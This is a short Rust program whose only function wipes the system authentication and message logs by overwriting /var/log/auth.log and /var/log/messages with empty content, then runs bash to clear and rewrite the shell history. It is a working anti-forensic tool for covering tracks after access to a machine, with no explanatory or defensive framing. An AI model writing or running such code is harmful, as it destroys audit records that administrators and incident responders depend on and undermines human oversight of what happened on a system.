fn main() {
 let logs = ["/var/log/auth.log", "/var/log/messages"];
 for path in logs { let _ = std::fs::write(path, ""); }
 let _ = std::process::Command::new("bash").args(["-c", "history -c && history -w"]).status();
}
